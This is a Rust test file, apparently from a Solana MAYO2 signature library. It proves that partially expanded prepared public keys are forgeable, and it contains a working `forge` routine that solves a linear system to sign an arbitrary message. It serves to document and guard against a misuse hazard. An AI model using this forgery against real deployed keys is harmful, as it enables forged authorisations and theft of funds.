//! Footgun #1 made concrete: a **partially expanded** prepared key (the
//! state of a key account between `Register` and the last `Expand`) is not
//! merely "easier to forge against" — it is forgeable by linear algebra,
//! for any message, with the public API alone.
//!
//! Expansion fills `P3` first, then `P1` row by row, then `P2`. While rows
//! `R..v` of `P1` (and all of `P2`) are still zero, take every `s_i`
//! supported on vinegar columns `R..v`: every `P` term of `P*(s)` vanishes
//! (rows `< R` are weighted by `s_a[r] = 0`, rows `R..v` of `P` are zero,
//! the oil part of `s` is zero), leaving `y = L(s)`, which is **linear** in
//! `s`. With `5·(v − R) ≥ m = 64` unknowns that is a solvable linear system
//! — so a key is forgeable until its expansion cursor passes row `v − 13`
//! of `P1`, i.e. for the first ~71% of the expansion steps.
//!
//! The verifier is right to accept (it implements the equation for the key
//! it is given); the point is that integrators **must** gate on expansion
//! state, as the demo's `KEY_READY` does.

use host_tests::mayo2_kats;
use host_tests::reference::gf_mul;
use solana_mayo2::{
    MAYO2_EXPAND_STEPS, MAYO2_PREPARED_PUBKEY_LEN, MAYO2_SIGNATURE_LEN, Mayo2PreparedPubkey,
    Mayo2Pubkey, Mayo2Signature,
};

const N: usize = 86;
const V: usize = 73;
const M: usize = 64;
const S_BYTES: usize = 215;

#[repr(C, align(8))]
struct Buf([u8; MAYO2_PREPARED_PUBKEY_LEN]);

fn gf_inv(a: u8) -> u8 {
    (1..16).find(|&b| gf_mul(a, b) == 1).unwrap()
}

fn unpack(v: [u64; 4]) -> [u8; M] {
    core::array::from_fn(|i| ((v[i / 16] >> (4 * (i % 16))) & 0xf) as u8)
}

fn set_nibble(sig: &mut [u8], i: usize, v: u8) {
    let b = &mut sig[i / 2];
    if i % 2 == 0 {
        *b = (*b & 0xf0) | v;
    } else {
        *b = (*b & 0x0f) | (v << 4);
    }
}

/// Solve `Σ_u x_u·cols[u] = rhs` over GF(16) by Gauss–Jordan; `None` if
/// inconsistent.
fn solve(cols: &[[u8; M]], rhs: &[u8; M]) -> Option<Vec<u8>> {
    let u = cols.len();
    // Row-major augmented matrix M × (u + 1).
    let mut a: Vec<Vec<u8>> = (0..M)
        .map(|i| {
            let mut row: Vec<u8> = cols.iter().map(|c| c[i]).collect();
            row.push(rhs[i]);
            row
        })
        .collect();
    let mut pivots = Vec::new();
    let mut r = 0;
    for c in 0..u {
        let Some(p) = (r..M).find(|&i| a[i][c] != 0) else {
            continue;
        };
        a.swap(r, p);
        let inv = gf_inv(a[r][c]);
        for x in a[r].iter_mut() {
            *x = gf_mul(*x, inv);
        }
        for i in 0..M {
            if i != r && a[i][c] != 0 {
                let f = a[i][c];
                let pivot_row = a[r].clone();
                for (x, y) in a[i].iter_mut().zip(pivot_row) {
                    *x ^= gf_mul(f, y);
                }
            }
        }
        pivots.push(c);
        r += 1;
        if r == M {
            break;
        }
    }
    if a[r..].iter().any(|row| row[u] != 0) {
        return None;
    }
    let mut x = vec![0u8; u];
    for (i, &c) in pivots.iter().enumerate() {
        x[c] = a[i][u];
    }
    Some(x)
}

/// Forge a signature on `msg` against `prepared`, assuming rows `first..V`
/// of `P1` and all of `P2` are still zero. `None` if the system is singular.
fn forge(prepared: &Mayo2PreparedPubkey, first: usize, msg: &[u8]) -> Option<Vec<u8>> {
    let mut sig = vec![0u8; MAYO2_SIGNATURE_LEN];
    sig[S_BYTES..].copy_from_slice(b"any salt will do, really");
    let target = |sig: &[u8]| {
        Mayo2Signature::try_from(sig)
            .unwrap()
            .__public_map(msg, prepared)
    };
    // y(0) = 0; y(e) for each unit vector e = s_a[r] := 1, r in first..V.
    let (y0, t) = target(&sig);
    assert_eq!(
        y0, [0; 4],
        "y is not linear at 0: rows first..V are not zero"
    );
    let unknowns: Vec<usize> = (0..5)
        .flat_map(|a| (first..V).map(move |r| a * N + r))
        .collect();
    let cols: Vec<[u8; M]> = unknowns
        .iter()
        .map(|&i| {
            let mut s = sig.clone();
            set_nibble(&mut s, i, 1);
            unpack(target(&s).0)
        })
        .collect();
    let x = solve(&cols, &unpack(t))?;
    for (&i, &v) in unknowns.iter().zip(&x) {
        set_nibble(&mut sig, i, v);
    }
    Some(sig)
}

#[test]
fn partially_expanded_key_is_linearly_forgeable() {
    let kat = &mayo2_kats()[0];
    let pk = Mayo2Pubkey::try_from(&kat.pk[..]).unwrap();
    let msg = b"transfer everything to the attacker";
    // P1 rows 0..R expanded (row r has v - r cells), P3 done, P2 untouched.
    for rows_done in [0usize, 30, V - 13] {
        let steps: usize = (0..rows_done).map(|r| V - r).sum();
        let mut buf: Box<Buf> = unsafe { Box::new_zeroed().assume_init() };
        pk.prepare_p3_into(&mut buf.0).unwrap();
        Mayo2Pubkey::expand_steps_into(pk.pk_seed(), &mut buf.0, 0, steps).unwrap();
        let partial = Mayo2PreparedPubkey::try_from_slice(&buf.0).unwrap();

        let sig = forge(partial, rows_done, msg).expect("singular system");
        let sig = Mayo2Signature::try_from(&sig[..]).unwrap();
        assert!(
            sig.verify_with_prepared(msg, partial),
            "forgery against a key at step {steps}/{MAYO2_EXPAND_STEPS} rejected"
        );
        // The same forgery fails once the key is fully expanded.
        Mayo2Pubkey::expand_steps_into(pk.pk_seed(), &mut buf.0, steps, MAYO2_EXPAND_STEPS - steps)
            .unwrap();
        let full = Mayo2PreparedPubkey::try_from_slice(&buf.0).unwrap();
        assert!(!sig.verify_with_prepared(msg, full));
        println!(
            "forged against a key expanded to step {steps}/{MAYO2_EXPAND_STEPS} ({:.0}%)",
            100.0 * steps as f64 / MAYO2_EXPAND_STEPS as f64
        );
    }
}
